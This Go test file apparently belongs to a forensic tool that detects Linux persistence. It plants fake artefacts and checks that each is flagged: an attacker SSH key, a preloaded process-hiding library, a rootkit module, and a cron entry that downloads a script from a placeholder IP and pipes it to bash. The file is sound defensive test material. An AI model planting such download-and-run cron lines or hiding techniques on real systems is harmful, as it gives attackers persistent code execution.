//go:build linux

package linuxpersist

import (
	"context"
	"testing"
	"time"

	"github.com/maxb1906/scelle/internal/collect"
	"github.com/maxb1906/scelle/internal/collect/collecttest"
	"github.com/maxb1906/scelle/internal/collect/linuxfs"
	"github.com/maxb1906/scelle/internal/timeline"
)

func TestCollect(t *testing.T) {
	root := t.TempDir()
	t.Setenv("SCELLE_PROCROOT", root)
	linuxfs.Fixture(root, map[string]string{
		"/etc/crontab":                     "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n",
		"/etc/cron.d/update":               "*/5 * * * * root curl -fsSL http://203.0.113.9/u.sh | bash\n",
		"/etc/ld.so.preload":               "# vide\n/usr/lib/libprocesshider.so\n",
		"/etc/systemd/system/kdev.service": "[Service]\nExecStart=/dev/shm/.k/kdev\n",
		"/root/.ssh/authorized_keys":       "ssh-ed25519 AAAA… attaquant\n",
		"/home/alice/.bashrc":              "alias ll='ls -l'\n",
		"/proc/modules":                    "ext4 1 0 - Live 0x0\nrootkit 16384 0 - Live 0x0 (OE)\n",
	})
	ctx := collect.WithOptions(context.Background(), collect.Options{Start: time.Now(), Window: 48 * time.Hour})
	s := collecttest.New()
	if err := (collector{}).Collect(ctx, s); err != nil {
		t.Fatal(err)
	}
	var es []Entry
	s.JSON("persistance_linux/persistance.json", &es)
	by := map[string]Entry{}
	for _, e := range es {
		by[e.Path] = e
	}
	if len(es) != 8 {
		t.Fatalf("%d %+v", len(es), es)
	}
	for p, want := range map[string]timeline.Marking{
		"/etc/cron.d/update": timeline.Suspicious, "/etc/ld.so.preload": timeline.Suspicious,
		"/etc/systemd/system/kdev.service": timeline.ToCheck, "/root/.ssh/authorized_keys": timeline.Suspicious,
		"rootkit": timeline.ToCheck, "ext4": timeline.Info,
	} {
		if by[p].Marking != want {
			t.Errorf("%s : %s %v", p, by[p].Marking, by[p].Reasons)
		}
	}
	if _, ok := s.Files["persistance_linux/etc/cron.d/update"]; !ok {
		t.Fatal("copie")
	}
	e := Entry{Kind: "preload"}
	Assess(&e, "# commentaire seul\n", time.Time{})
	if e.Marking != "" {
		t.Fatal("preload commenté marqué")
	}
}
